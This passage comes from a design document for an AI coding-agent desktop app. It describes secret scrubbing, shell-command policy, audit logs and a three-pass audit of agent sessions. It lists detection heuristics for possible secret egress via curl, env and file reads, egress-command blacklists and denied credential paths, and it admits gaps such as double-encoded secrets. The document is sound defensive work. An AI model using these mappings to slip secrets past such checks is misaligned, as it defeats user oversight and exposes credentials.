1. `session-start` — session start (records `previousSessionId`, chain is
   traceable)
2. `user-input` — **scrubbed** input + raw byte count + redactions
3. `tool-call-decided` — policy / safety decision + stage + reason
4. `tool-call-completed` — execution result + redactions + error
5. `assistant-turn` — complete round of output + `systemPromptFingerprint` +
   `durationMs`
6. `reasoning-chunk` — streaming reasoning fragments (**legacy**: since
   round-114, reasoning is batched into the `assistant-turn.reasoning` field;
   this event is kept only for replaying old JSONL)
7. `error` — error events

`UserInputEvent.text` is the scrubbed text, **not** the raw input — the JSONL
file itself cannot leak secrets.

For messages carrying images, the `user-input` event records only the
`images: [{ mime, bytes }]` **metadata** (type and byte count) — the image
content itself never lands in the audit JSONL (2026-10-02, pasted images);
the debug capture's history filter serializes only role + content, so
`Message.images` never enters a debug dump (locked by the
`debug_history_filter_never_serializes_images` test). Neither layer contains
image bytes, which makes "no images in audit / export" structural. The
front-end 32 MiB live-budget eviction (2026-11-12, §2 / §4.2.1) does not
change this: eviction only drops the in-memory dataURL strong reference —
audit and debug still carry metadata only, zero image bytes.

The generic Agent config optimization (§8.3, 2026-10-21; 6 kinds since 2026-10-24)
writes these event kinds:
`config-optimize-proposed` / `config-optimize-granted` /
`config-optimize-applied` / `config-optimize-rolled-back` /
`config-optimize-apply-failed` (verification failed **and** the automatic
rollback failed too) / `config-optimize-undone` (the user explicitly undid an
applied change; written as a zero-value event only on a real restore, and kept
distinct from the automatic rollback). The shell writes them into the
**audit JSONL of the
same session** (not only to app_log); the payload contains only the
agent_id, the proposal_id, the item counts and the **key names** — values
never enter the audit trail, app_log, or the LLM context.

The model gateway (§7.11, 2026-10-13) writes a separate (gateway-only) event kind,
`gateway-scrub`: written by the gateway process itself (session fixed
`"gateway"`, independent of any chat session), it records **only category
counts / byte counts / path / agent / action (tokenized / warned /
unknown-path) — never the request body, truths, or restored token values**.
"Zero content" is a hard invariant locked by gateway-side tests; the
frontend `auditTypes.ts` carries the mirror type.

### 9.1 Three-Layer Evaluation

Settings → Audit → "Evaluate" runs three passes against a saved session:

**Pass 1 · Rule Replay** — Re-runs the current versions of policy + safety +
scrub rules against recorded `tool-call-decided` events. **Any decision /
stage / reason drift is flagged** — after a rule upgrade, it's immediately
visible which past decisions would be different today.

**Pass 2 · Anomaly Heuristics** (4 rules):
- `reader-without-redaction`: `cat` / `head` / etc. read-type ran but the
  scrubber did not hit (skipped when explicitly `trusted_read` stage)
- `network-without-redaction`: `curl` output > 200B but no redaction
- `env-without-redaction`: `env` output contains `KEY=val` but no redaction
- `tool-call-without-reasoning-reflection`: thinking mode is on, but no
  reasoning chunk in the prior 60s window (the LLM did not reflect before
  issuing the command)

**Pass 3 · LLM-as-judge** — The only code path that still uses the Vercel AI
SDK v6 `streamText` (the main chat runs in Rust). The judge always runs in
thinking mode — auditing is a compliance-critical behavior, not a user
preference. The judge's own COT is captured into `JudgeResult.cot`, viewable
expandable in the UI to show "why this judgment".

Judge network traffic uses a dedicated application-proxy-aware **Rust transport**
reachable only through the `audit_judge_reserve` / `audit_judge_fetch` /
`audit_judge_cancel` IPC commands — never a generic WebView fetch fallback. It
accepts only POST Chat Completions, disables redirects, applies a 120s total /
15s connection timeout, caps requests at 4 MiB, API keys at 16 KiB and responses
at 8 MiB, and buffers SSE for the SDK parser. Cancellation aborts the actual Rust
request; error bodies, sensitive headers and credentials are not echoed. The
judge uses API-key credentials only (OAuth tokens are not exposed to this path).

### 9.2 Why Three Layers Are Needed

The failure mode of ordinary LLM agents is "execute silently, and only notice
the mistake afterward". kaya's design philosophy: you should be able to **fully
replay** every action the AI took, including **why** it took that action.
Audit log + three-layer evaluation = a complete "post-hoc forensics" capability
that gives "did the AI send my secret out?" a verifiable answer.

---

## 10. Ollama Path: No Inference or Conversation / Tool Content Egress

Settings → Provider picks **Ollama**, start `ollama serve`, fully local inference:

- Inference and conversation / tool content never leave your machine
- The signed-in usage heartbeat and explicitly consented cloud Token usage upload are separate channels, independent of the provider choice
- No API Key required
- Audit / conversation / debug still follow the local rules for disk writes
- Use cases: privacy-sensitive work, offline development

---

## 11. Test Coverage

### 11.1 Rust Side (`cargo test --lib`)

| File | Test count | Locked invariants |
|---|---|---|
| `crates/kaya-core/src/llm/scrub.rs` | 181 | 30+ secret regexes + whole PEM block matching + three-level strictness mapping; 2026-08-20 review C3: JSON-form `"api_key": "…"` quoted-value recognition (`scrubs_api_key_json_quoted_value`); v3.0.7 (2026-10-08): unterminated-PEM fallback / entropy `_`-`-` charset widening + UUID guard / 8 gitleaks-aligned patterns / AWS_KEY_RE and Bearer alignment / `scrub_env_value` / URL-credential protocol expansion; same batch (2026-10-08): encoded-secret decode-and-rescan layer, 9 fixtures (§7.9); 2026-10-13 (model gateway T2/T3): gateway rule-table export (`gateway_rules()` 42-entry order tripwire + `gateway_high_entropy_hit`) + parity / high-entropy-semantics tests; 2026-11-25: URL-credential password segments allow a literal `@`, colons and generic empty usernames (mirrored on both sides) + both rules enter the gateway table as Generic; 2026-11-26 review: password boundaries keep only userinfo-illegal characters (legal sub-delims and `^` `|` `` ` `` `<` `>` stay in the segment, `?` `#` do not truncate, `"` blocks JSON cross-field swallowing), a bare-userinfo branch restores base coverage, empty passwords no longer match, TS linear scanner + fixed-seed differential parity, gateway URL overlap fail-closed (identifiers embedding a placeholder round-trip through the existing unit expansion) and a wiremock round trip |
| `crates/kaya-core/src/llm/policy.rs` | 319 | 3 semantic tables + permanent blacklist + allowlist-miss + pipeline segmentation + trusted read + trusted download (round-57) + `..`/prefix-similarity escapes; 2026-08-20 review C1/C2: inline flag values (`--name=value` / `-eSCRIPT`) + pipeline-position explicit-path demotion + tr/cut/sort/uniq false-positive regression (re-measured 2026-09-19, see §5.1); v3.0.7 (2026-10-08): multi-line segmentation / zsh `=(` and glob qualifiers / brace denial / dangerous env-prefix names / Select-String fail-closed / Windows trailing characters / credential-directory hard denial moved up / IM sensitive-subtree read denial; same batch (2026-10-08): `ping`/`traceroute`/`nslookup`/`dig`/`host` removed from METADATA (CVE-2025-55284, §5.1) |
| `crates/kaya-core/src/llm/safety.rs` | 135 | DANGEROUS/REPL/OPERATION + heredoc/$(...)/`...` recursion |
| `crates/kaya-core/src/llm/user_input_guard.rs` | 12 | backend runs the same pipeline; prevents devtools direct-invoke from bypassing the front-end guard (round-71 +6) |
| `crates/kaya-core/src/agents/config.rs` | 27 | read-modify-write preserves unknown keys + per-agent deny tables (execution / privilege-escalation) + **the model-identity deny table `denied_model_identity_keys` (four agents; claude-code additionally has the 12-key `env` sub-table; 2026-09-10)** + codex's `model_providers` is now wholesale denied by the model-identity deny keys (`denied_patch_nested` remains as an extension point, currently always `None`) + 0o600 atomic writes and tightening of legacy 0644 (2026-08-20 review C3) |
| `crates/kaya-core/src/llm/agent.rs` + `agent_loop_tests.rs` | 25 + 73 = 98 | abort flag RAII + stream-idle watchdog + debug response guard + scripted `run_chat_loop` harness (round-117; 2026-09-19 added scripted dispatch / verify turn cases for the task queue — the test-section promise of spec `2026-09-19-agent-task-queue-design.md`) + debug modelProvider full-domain mapping lock (recounted 2026-09-04, correcting the stale 33) |
| `crates/kaya-core/src/llm/openai_compatible.rs` | 91 | preset dispatch + thinking_params per provider (incl. deepseek-chat exclusion; recounted after the 2026-09-04 preset expansion — Kimi/MiniMax/GLM/OpenCodeZen/Qwen/SiliconFlow) |
| `crates/kaya-core/src/llm/yunhou_chat.rs` | 93 | builtin-chat message conversion / protocol-shape pairing repair / SSE parsing / tool aggregation / error mapping / mock-upstream end-to-end (round-138) + the old client-side hard trim is removed: `MAX_BUILTIN_TOOLS` (=16) is kept only as a legacy constant for historical tests and no longer drives desktop trimming or the error message; `yunhou_chat_does_not_trim_messages_system_bytes_or_tools` asserts 30 messages / 40 KiB system / 24 tools are sent in full |
| `src-tauri/src/llm_commands.rs::tests` | 73 | wire-format lock: snake_case OK / camelCase MUST fail (prevents "undefined" mis-diagnosis) + `chat_args_accepts_builtin_chat_flag` (round-138) + schedules field wire (recounted 2026-09-19, correcting the stale 13) + **desktop base tool set** (2026-10-22: base set is always 15 / non-droppable tool count ≤ the builtin-proxy cap / base-set drift detection for missing·unexpected / environment-missing exemption / **drift warn deduplicated per shape** — the same shape is reported once, a changed shape is reported again) + the old tool trim is removed from the production path; `remember_tools_trimmed` is only a cfg(test) helper for the old dedup test and no longer emits `llm_chat.tools_trimmed` |
| `crates/kaya-core/src/gateway/` + `crates/kaya-core/tests/gateway_proxy.rs` | 1050 + 19 = 1069 | Model gateway Phase 1 (2026-10-13, §7.11): content-addressed token determinism (byte-identical tokens for the same secret across requests) / shape preservation + single-line alphabet / in-memory vault (4096-entry FIFO) / SSE cross-chunk restore / three-protocol pass-through + hop-by-hop header stripping / placeholders and aliases never leave the gateway (hard assertion after injection) / unknown-path D8+E1 / zero-content audit invariant + cross-sink warn on audit-write failure; 19 wiremock integration tests (full tokenize-restore round trips / Strict-tier alias survival / structured 502 / without_url / URL credential token upstream + byte-exact downstream restore); 2026-10-18 PR #107: late second-401 / refresh-failure cleanup and replacement use expected-bearer CAS and cannot overwrite newer credentials; 2026-11-25: URL credentials (including a literal `@` in the password) are tokenized at Minimal / Balanced / Strict, idempotently and restorable by `TokenRestorer`; 2026-11-26: passwords and usernames containing `?` / `#` / DB `[` `]` / legal sub-delims / `^` `|` `` ` `` `<` `>` are tokenized whole, bare userinfo coverage is restored, empty passwords no longer match, cross-restore-boundary placeholder partial overlaps fail closed (identifiers embedding a placeholder round-trip through the existing unit expansion), and the flow round-trips through a wiremock end-to-end test; 2026-11-27: added loopback tokenless / `strict_unknown` precedence, authenticated + tokenless `gateway-scrub` audit, and generic Responses→Chat adapter regressions |
| `src-tauri/src/gateway_tauri.rs::tests` | 125 | Gateway shell layer (2026-10-13): enable/disable mutual-exclusion serialization / owner mutual exclusion (blocked fail-closed) / port fallback persistence / snapshot push & boot reconciliation / wire shapes (snake_case double-wrapped); recounted 17→24 (2026-10-15) → 37 (2026-10-18, Phase 3 + PR #107 race regressions); PR #131 review added the migration-version-stamp fault-injection case (2026-10-24) → 53 after the privacy clearable-count fix (2026-10-24) → 61 measured against the current post-rebase working tree (2026-10-25) |
| `src-tauri/src/model_discovery.rs` | — | Explicit online discovery returns candidates only: `{data:[…]}`, at most 500 IDs, 2 MiB, and 10 seconds, with application proxy policy and no redirects. IDs are trimmed, checked and deduplicated; known credential prefixes, bearer strings, webhooks, bot tokens and opaque credential shapes are skipped and counted. Signed-out or expired OAuth, uncredentialed remote endpoints and the static ChatGPT catalog fail closed. Before returning candidates, Rust checks the edit revision and the credential digest used. No library, backup, binding or route write. |
| `crates/kaya-core/src/oauth/` (all modules, recursively) | 93 | Provider OAuth (2026-10-17, Phase 3): RFC 8628 begin / poll state machine (authorization_pending / slow_down / denied / expired / 5xx retry) / interval clamped to 1–30 s + 15 min deadline / bounded 64 KiB response read / Kimi official constants and the **four** `X-Msh-*` headers (no hostname / model / OS fingerprint) / verification-URL host allowlist / refresh-token rotation and retry / 401-retry client / permanent `invalid_grant`-class failures split from 401·403 / poll 401·403 and `invalid_client` treated as terminal / `expires_in` clamped to 30 days / https gate on credential endpoints; all errors are fixed sentinels and device_code / tokens never reach Debug or logs |
| `src-tauri/src/provider_auth.rs` | 29 | `resolve_bearer` lifecycle (2026-10-17): refresh within 300 s of expiry / per-provider refresh single-flight (re-read under the lock; return the replaced bundle directly) / `ForceAfter401` forced refresh / refresh 401·403 → in-memory expired marker / transient failure returns the old token (Automatic) or `oauth_refresh_failed` (ForceAfter401) / logout revocation ordered against in-flight refreshes; a second 401 marks expired only when the rejected bearer is still current; tokens only ever enter or leave the keychain / memory |
| `src-tauri/src/provider_oauth.rs` | 30 | OAuth commands and flow lifecycle (2026-10-17): start validation chain (provider → auth_kind → preset → startable catalog; coming / no-oauth always fail-closed) / six-state status derivation (pending / denied / expired / error terminal states are sticky; with no entry, bundle presence + expired marker) / idempotent cancel / logout clears credentials locally only + library List sync / generation checks plus the atomic `flows.complete` commit linearization point (late flow write-backs fail closed) / post_commit fires only on a successful commit / wire DTOs carry no device_code or token |
| `src-tauri/src/provider_chat.rs` | 21 | Unified Chat resolver (2026-10-17, Phase 3 Task 5): `provider_id = None` keeps the old path byte-for-byte / library-resolved endpoint + model availability (disabled / protocol not covered fail-closed) / OAuth bearer injection + one forced-refresh retry on 401 / api_key vs oauth credential split (API Key 401 is never replayed) / a late second 401 cannot mask newer credentials; wire api_key / base_url are ignored |

Counts use line-anchored `#[test]` and `#[tokio::test(...)]` attributes across platform cfgs. Gateway counts include adapters and private TLS tests. There are 181 scrub tests, 1050 gateway-core tests, 19 gateway integration tests and 125 Tauri gateway tests in source. Use the resource-locked `npm run test:rust:workspace` for executed results.

> These numbers are actual static measurements for the modules above, not
> estimates. After changing privacy-related code you must re-count and update
> this section; do not substitute a workspace total — which may be affected by
> the known parallel PTY flake — for the per-module counts.


### 11.2 TS Side (`npm test`)

- `src/lib/__tests__/scrubber.test.ts` — TS mirror tests; locks whole-block PEM,
  multiple keys independent, public key not mis-flagged
- `src/lib/__tests__/runShellPolicy.test.ts` — policy TS mirror
- `src/lib/__tests__/safety.test.ts` — safety TS mirror
- `src/lib/__tests__/userInputGuard.test.ts` — `originalBytes` reflects raw
  input, whole-block PEM, emojis not cut
- `src/lib/__tests__/audit.test.ts` / `auditEval.test.ts` — JSONL recorder
  + 3-pass evaluator
- `scripts/native-headless-renderer.test.mjs` (Node's built-in test runner; part of
  `npm test`'s `test:scripts` stage — the CI `test-ts` leg runs `npm ci` and
  therefore **really executes** the renderer, while a bare Rust leg without
  `node_modules` **skips explicitly**) — locks the rendering contract of
  `src-tauri/src/agent_runtime/native_headless.mjs`: stdout is `{text, styles}`;
  the text is **per screen row** (row index == screen row index, trailing blank
  rows trimmed); `styles` are **per cell** spans (screen row + terminal-cell
  column range + background index); the **default background produces no span**
  (focus evidence only accepts an explicit background — a default-background
  span would make the focused row ambiguous); a wide character occupies **two
  cells**; invalid input **exits non-zero** (the harness treats that as a
  render failure instead of silently accepting an empty frame). Rendering is a
  **pure in-memory** transform: it reads no file, sends no network request,
  writes nothing to disk, and its output goes back to the caller only.
  **Division of labour**: the JS side locks the renderer's **raw per-cell
  output**; the layer that merges those cells into *continuous same-background
  spans* lives on the **Python** side (`native_harness.py`'s
  `_coalesce_styles`) and is locked by **pure Python** cases in
  `test_native_harness.py` (they need neither node nor `@xterm/headless`, so
  they also run on the Rust CI leg that has no `node_modules` — the key
  bridge for focus evidence is no longer a blind spot in CI).
- `tests/e2e/model-provider-discovery.spec.ts` (Playwright mock) verifies no automatic discovery on open, sign-in or save; a click returns candidates only. Failures do not edit the library, selection edits only the draft, and an explicit save updates the mirror. The mock does not prove real credentials or upstream availability.
- `tests/e2e/model-oauth.spec.ts` (Playwright, mock shim) — provider OAuth
  frontend flow: sign-in pending (user_code / copy / open verification page /
  cancel) → authorized → Chat wire (`provider_id` present, api_key / base_url
  not on the wire) → sign-out back to idle with the library entry kept;
  expired / denied / error states + re-login entry; **the unopened OAuth
  form**: the shipped catalog (API Key only) renders no OAuth entry, and a
  synthetic coming fixture covers the disabled-option branch — both with
  zero `provider_oauth_start`; no token wording in frontend request
  parameters or localStorage. **Boundary**: the mock proves frontend
  orchestration and wire shapes only; it does not stand in for real Kimi
  protocol compatibility / token lifecycle (locked by Rust cargo tests);
  endpoint / key selection is locked by the cargo tests in
  `src-tauri/src/provider_chat.rs`, and e2e no longer asserts the plaintext
  wire

### 11.3 TS Mirror ↔ Rust Synchronization (Critical!)

`src/lib/{safety,runShellPolicy,scrubber}.ts` is the **deterministic replay
mirror** of the Rust side, **not** a live gate (the actual live gate lives on
the Rust side). Why it exists: the audit-judge Pass 1 replays recorded
`tool-call-decided` events using the TS mirror. **Any Rust-side rule change
must be synchronized in the TS mirror, or the audit judge will report
decision-drift forever** (this is locked by test; see `auditEval.test.ts`).
When changing:

1. Change the Rust side first (unit tests pass)
2. Synchronize the TS mirror
3. TS mirror tests pass
4. Run auditEval tests (Pass 1 drift = 0)
5. Update the relevant parts of PRIVACY.md / README.md

### 11.4 Known High-Frequency Drift Points

- Token regexes such as `aws-access-key` / `github-pat-*` — character classes
  (`[A-Za-z0-9]` vs `[A-Za-z0-9_]` have drifted twice, each time locking in a
  round of regression tests)
- PEM type variants (round-5 added `ENCRYPTED`, round-7 added
  `private key PRIVATE KEY`; each time adding a new BEGIN/END alternation pair)
- Naming mapping (front-end `strict` ≠ Rust `Strict`, intentionally inverted)
- Placeholder format (round-19 unified to `[REDACTED:<category>]`;
  previously Rust `[<category>]` / TS `[REDACTED:<category>]` coexisted)

---

## 12. Known Limitations / What We Don't Do

- **Multi-layer nested encoding remains a known limitation** (rewritten
  2026-10-08) — single-layer base64 / hex encoded secrets are now covered
  by the encoded-secret decode-and-rescan layer (§7.9: decode, rescan with
  the Tier-0 concrete pattern set, redact the whole span only on a hit);
  **double-or-deeper nesting** (e.g. `base64(base64(secret))`) is
  deliberately not recursive (depth 1) and remains a known limitation. The
  scrubber is ultimately regex-based defense-in-depth: don't rely on it as
  the last line, rely on the policy blacklist to reject the egress commands
  first.
- **LLM context lives on the LLM side** — we scrub what we send out, but we
  have no control over the LLM provider's own server-side logs / cache
  policies. Choosing the Ollama path eliminates this layer entirely.
- **The API Key still travels in the LLM auth header** — this is protocol
  design, unavoidable. But it does not enter the request body and is not
  recorded in the audit log.
- **Once trusted read is allowed, the entire file is exposed** — put a 1 MB
  log into `~/.kaya/` and the LLM can `cat` the whole thing. The scrubber
  still runs, but if the log contains 1 MB of random data, sed/grep will pull
  the whole thing into the LLM context and blow the token budget — the
  consequence is task failure, not leak.
- **Commands you type directly into the terminal are not intercepted by any
  gate** — this is a design decision (the user's shell is the user's
  responsibility), not a vulnerability.
- **Image capability is deliberately narrow (2026-10-02)** — no drag-and-drop
  upload, no image annotation, no image generation or editing; and no
  auto-pasting into an agent's input line (terminal_write is a text channel —
  physically impossible). The "send to agent" button only hands the **absolute
  path** under `~/.kaya/tmp-images/` to the driven coding agent as text; the
  agent reads the file itself, and whether the agent supports reading images is
  outside kaya's judgment.
- **macOS desktop only (no Linux desktop release; Windows edition discontinued)** — the desktop app currently ships for macOS Universal only (the historical Windows x64 semantics layer is documented in §5.3); Linux is supported by kaya-cli only.
- **Gateway start/stop cannot save running agents (2026-10-13, declared expected behavior)** — exit write-back / boot reconciliation only fixes configs for agents started *in the future*; when the gateway stops or kaya crashes, an **already-running** agent process (whose env was already injected with the gateway address) keeps pointing at the dead port, and its requests fail until the user restarts that agent. When kaya is force-killed there is no write-back chance at all — the dead-config window lasts until the next kaya launch, when boot reconciliation self-heals (§7.11). Separately, the gateway Phase 1 PII detection **does not cover IP addresses** (a decided deviation — rationale and consequences in the final block of §7.11)

---

## 13. Checklist When Modifying Privacy-Related Code

Every change must at minimum:

- [ ] **Update Rust side + TS mirror in sync** (otherwise audit-judge Pass 1
      reports drift)
- [ ] Adding a new secret category: add cargo unit test + Vitest unit test
- [ ] Touching the scrub-level mapping: update the
      `scrub.rs::frontend_name_to_scrub_level` header comment
- [ ] Touching the placeholder format: synchronize the placeholder construction
      points in `scrub.rs` and `scrubber.ts`
- [ ] Changing the user-input pipeline: synchronize the three places
      `userInputGuard.ts` (front-end) + `user_input_guard.rs` (Rust) +
      `input_guard.rs` (CLI)
- [ ] Touching the memory subsystem (`crates/kaya-core/src/memory/`, the
      Codex memory commands or the recall path), update
      §8.1 in sync, keeping `docs/PRIVACY.md` and this file symmetric
- [ ] Touching the model gateway (`crates/kaya-core/src/gateway/`,
      `src-tauri/src/gateway_tauri.rs`): tokenization detection rules share
      the Chat scrub source (`scrub.rs::gateway_rules` — rule evolution
      still follows the "Rust table + TS mirror in the same PR" discipline);
      **zero-content audit** and "placeholder tokens / `kaya/<slug>`
      (legacy `kaya/<entry_id>`) aliases never leave the gateway" are hard
      invariants whose tests must keep passing; update §7.11 in sync (both
      languages)
- [ ] After changes, run `npm test && npm run test:rust:workspace` — all green
- [ ] Update the relevant parts of `docs/PRIVACY.md` (if "Known Limitations"
      or "Test Coverage" changed, the doc must reflect it)
- [ ] Before each release (once per version, since 2026-10-09): check the
      version's diff against the current **OWASP Top 10 for Agentic
      Applications** (ASI01–10, first edition 2025-12, companion resources
      updated quarterly, genai.owasp.org — always check against the current
      edition, not memory) for every new capability surface in the diff
      (new tools / new channels / new on-disk domains / new egress paths);
      fix identified gaps or record the rejection rationale (executed in
      step 1 of the release skill)

---

## 14. One-Sentence Summary

> Review the selected project and the files under `~/.kaya/` before using desktop Chat. The model may receive file contents in redacted tool output. Restricted channels have narrower permissions.

### Version-range review hardening (2026-10-22)

- `agents/`, `agent-state/`, `gateway/`, `agent-config-snapshots/`, `agent-tune/`, and `usage/` are control-plane write-denied directories for trusted downloads and shell redirects, including Claude launch settings that can contain hooks. Comparisons ignore directory case on macOS/Windows. Rust and TS policy mirrors agree, and a regression checks that every built-in data directory has write protection.
- `agents/`, `gateway/`, and `agent-config-snapshots/`, plus `model-library.json`, its atomic-write temp file `model-library.kaya-tmp`, and backup/migration copies, are sensitive read-denied paths for IM channel turns (the flag is set only for IM turns; remote SPA is not in scope, and under Cross-Device Collaboration v2 remote nodes run no LLM and expose no generic file-read surface). This also protects user env and custom-header values that do not look like secrets. This covers explicit paths, pipeline operands, redirected input, content counts, and implicit recursive cwd reads. Desktop/CLI trusted-read authorization is unchanged: record queries never automatically inject original text into LLM context, while local users can still explicitly read trusted files within that existing boundary.
- The cloud usage upload's **local state** (`~/.kaya/usage/upload-<deployment>.json` and its atomic-write temp file `usage/upload-<deployment>.json.tmp`, holding the account id, device id and provider dimension mapping; **per deployment since 2026-10-30** — cn / intl are two separate clouds and accounts and each keeps its own state file, while the old shared `usage/upload.json` is only a one-time migration source) joins the **IM channel turns'** sensitive read-denied list (the flag is set only for IM turns; remote SPA turns reuse the desktop context and under Cross-Device Collaboration v2 remote nodes run no LLM and expose no generic file-read surface or `run_shell`, so neither is covered — see the honest-scope note in §4.7): a trusted-read hit on those **two exact paths** is denied with `[policy:trusted-read-miss]`, with the same case-folding semantics (macOS / Windows lowercase, Linux case-sensitive). **The `usage/` subtree is judged per path, admitting only the usage event files**: the directory itself (an explicit-path recursive read `grep -r x ~/.kaya/usage`, or a bare recursive search with cwd set to that directory), the state files, the atomic-write temp file, the cross-process lock file, and every wildcard form that would match them (`~/.kaya/usage/*`, `upload.json*`, `upload-*.json*` — the lexical layer cannot expand wildcards, so blocking exact paths alone does not hold) are denied. The **usage event files** (`usage/events-YYYY-MM-DD.jsonl`, counts plus provider / model identifiers only) stay readable, and the `usage/` subtree is **not** on the sensitive-directory list. Desktop/CLI trusted-read authorization is unchanged.
- Restore patches wait in the background for their request's tokenize records to persist, without blocking responses. Tests disable privacy writes or inject temporary directories so they cannot write real user data.

- API-key updates: before replacing or clearing a key, the library durably records a `credential_pending` marker containing only the provider ID. The provider commit clears it atomically. Failures roll back and verify the old key; unverified recovery keeps the marker and blocks outbound key reads even after restart. Explicitly re-enter or clear the key and save to recover. Remote BYOK fallback and frontend key hydration (including the audit judge's in-memory key) use the same gate; a security rejection cannot fall back to legacy or cached keys. Ordinary edits to saved providers do not rewrite auto-filled keys. This follows the existing single-process store-lock contract and does not claim cross-process atomicity.
- Credential/target consistency: API-key preparation outside model-library mutations checks the provider snapshot and reads the key under the same store lock. Long-lived IM/auxiliary clients resolve the current target for each request. An already-started OAuth refresh/commit retains its transaction lock after its waiter is cancelled; logout waits for that commit before deleting credentials. Already-started system credential writes are not claimed to be forcibly cancellable.

Current source-attribute counts are synchronized in the table above. Historical recount paragraphs describe past snapshots only.

### Current local credentials, recovery and runtime boundaries

Bracketed-paste recovery tracks only the user-input channel, using bounded marker-prefix, open/closed/uncertain state and one instance identity in memory. It retains no paste content; this metadata never enters persistence, logs, audit, IPC replies or sessionStorage. Only an independent manual single-byte Ctrl+C may prepend the fixed `ESC[201~` when that same instance may have an unfinished paste. Both sequences are written under the same recovery ticket, lease and writer lock, after prior in-flight writes finish. Only a successful real write and flush may clear quarantine for the original ticket epoch; failure or timeout keeps it quarantined. A different target never receives the old paste's closing marker. Recovery neither replays content nor adds Enter, does not track every writer, and confirms delivery of the closing marker and cancel key rather than proving that the application cleared its input.

Model-library `.bak`, `.migrated-v1-*` and `.migrated-protocols-*` backups may contain quasi-sensitive original endpoints and custom headers. They stay on this machine, can be deleted manually, and currently have no automatic retention period. Optional OAuth `account_id` is ChatGPT-only and is persisted in the same system-keychain bundle as access/refresh tokens, not just memory. Credential IPC, logs and audit never expose it.

Credential-deletion boundary (PR #203, 2026-11-23): deleting a saved provider goes only through the revision-checked `model_library_delete` preflight; a conflict or stale refusal never touches any credential and never falls back to a generic key delete. When the user confirms deletion of an unpushed legacy Chat entry (historical `m_` id), only that entry's own keychain key (`llm_api_key_<m_id>`) is removed — via a per-ID in-memory single-flight lease shared with push migration, explicit legacy saves and the legacy copy-forward, so late responses arriving after deletion cannot rewrite the slot. The old shared key `llm_api_key`, other providers' `p_` keys and OAuth entries are never touched, and no secret material is read, displayed or logged; a keychain refusal keeps the entry with a visible retryable error. Orphan old keys left behind after a successful push (`m_`→`p_`) are not automatically reclaimed; that is a follow-up hygiene item.

New vault writes use persistent inode locks under `~/.kaya/vault-locks/`, keyed by actual service/account including isolated dev namespaces (0700 directory, 0600 files, names encode non-secret namespace only). The two-second bounded lock covers schema checks, migration and all legacy cleanup, read/modify/write/read-back retries; failure prevents writes. Lock files remain and process exit releases the lock. Rust/TS policy denies writes to this control directory and diagnostics exclude it. Flat string-map storage retains string schema metadata; unknown or malformed versions reject writes without discarding legacy sources. Older binaries do not follow this lock protocol and remain a cross-version concurrency boundary.

Optional message `turn_identity` is an exact lifecycle anchor stamped only by Tauri. Four local recovery IPCs reconcile active leases and 32 completed projections without a TTL guess. A holder absent from a partial snapshot is not thereby finished. Recovery metadata stays local; explicit provider-message conversion excludes it. Store v69 introduced recovery metadata.

Store v72 adds `pendingChatThread` to the `kaya` key in `localStorage` (initially `null` on upgrade). It records the local session, conversation, first send attempt and optional opaque thread fingerprint, or marks the binding as invalid. The fingerprint grants no access and is never sent to the model. `/sessions` shows only messages belonging to the selected thread. Kaya verifies the route, workspace, access and erasure generation both on opening and on the first text-only send. Reloading or explicit rejection keeps the first send bound to that thread. Only a matching submission receipt confirms it. If the binding no longer matches, reopen the session or start a new one.

Runtime configuration allows at most 32 steps per field and 96 total within one 45-second request budget; each 30-second field limit is capped by remaining time after a bounded share is reserved for later fields (the reservation only guarantees later fields an execution opportunity, not that a multi-field save fully succeeds). Claude model-picker list navigation has its own **separate 48-step bound** (it only widens arrow-key presses; the shared field step count stays 32, while picker reopen / commit still spend the shared budget rather than the 48 list steps), and exhausting it fails closed. Identity/catalog evidence shares that deadline and single-flight; diagnostics wait separately under single-flight. Immediate runtime projection uses only the in-memory registry and verified fields with scrub; normal watchers still enrich library/hook metadata. Read failures clear verified/UI projections but retain roster identity. In-memory IdleProof binds instance, frame and resize with no age threshold. A fresh exact Codex effort refusal returns only a safe model alias and available values from the closed set; terminal text never enters IPC, logs, audit, diagnostics or persistence. Evidence lives only in the current pane/instance's volatile queue record and expires on replacement. It narrows only that instance's candidates, never selects a replacement or rewrites global model declarations; config optimization uses only model-library metadata for deterministic mismatch checks.

Launching an agent from the local menu or detail page is separate from automatic dispatch. Only the first non-empty ticket on that exact new PTY can send the catalog command plus one CR, with no line-clearing key. A write receipt and an observed foreground instance are distinct. Kaya does not retry when proof is missing. Launch diagnostics contain the phase, agent ID, pane ID and attempt ID only; no command, cwd, PATH, screen contents or credential.

For multi-part pastes on Windows, Kaya compares a bounded set of session process IDs, parent IDs and start times from existing snapshots. This evidence stays in memory, contains no command lines or paths and never enters IPC, logs, audits or persistent storage. After acquiring the write lock for each part, including the last, Kaya checks the existing observation without polling again. A change or incomplete evidence, including an invalid parent ID for the root process, stops the paste. A clipboard write failure shows a fixed message without the selection or system error text.

User input uses session-level decimal u64 sequence numbers. Synchronous Channel acknowledgement follows the real write. The backend FIFO is bounded to 64 tickets/256KiB and 50 seconds per call; sessionStorage retains at most 128 sessionId/seq metadata entries without text. Gaps, overflow or uncertain cleanup quarantine input until an explicit independent manual Ctrl+C succeeds or the real PTY is replaced. Old tickets/Ctrl+C never write to a new instance. When no byte was written and the slow sample stably confirms a different foreground instance, only the current ticket is rejected: no new quarantine is created and any existing quarantine remains intact. Unknown identities, failures after a cleanup key, and real write failures still quarantine. Resume input still requires shell idleness first, and an unstable fast sample during the transition remains quarantined. New Windows PTYs wait up to five seconds for the same single-flight watcher to publish a valid identity for their exact session/domain before returning session_id or registering a writer. Failure cleans only that session and retains initialCommand for the frontend reconnect path. Late old-domain samples cannot ready a replacement, and readiness never clears quarantine. Unknown identities during live input may still reject input; evidence collection takes up to two seconds before Ctrl+C. Windows hardware and cross-compilation have not been verified. **Evidence platforms are recorded separately**: every isolated live proof quoted below was collected on **macOS** (`sandbox-exec` isolation); **Windows has no live acceptance** — the macOS results must not be extrapolated to Windows (its PTY, rendering and focus shapes were never captured, so the fields are treated as unverified there). Kimi Permission has a three-instance session-only proof from an isolated Kimi Code 2.5.0 session: instance A changes, a second instance **running concurrently with A** does not change, and a fresh default instance keeps the default. On the configuration side the HOME manifest is baselined once A and B are stable, and the post-operation difference may only land inside a log/cache allowlist; the temporary HOME gains no permission or thinking default and `config.toml` stays byte-identical. The backend execution table, the adapter and the frontend control therefore all expose it; when the current state is Plan the field stays unsupported with zero keystrokes (Plan is never left implicitly). Kimi's thinking level is verified by reopening the `/effort` picker and reading the current level: Kimi Code 2.5.0 only renders the `thinking:` status segment for models that declare thinking capability, so the status line is not an authoritative source. Kimi model/thinking and all three Claude fields remain. Codex model has a three-instance session-only proof from an isolated 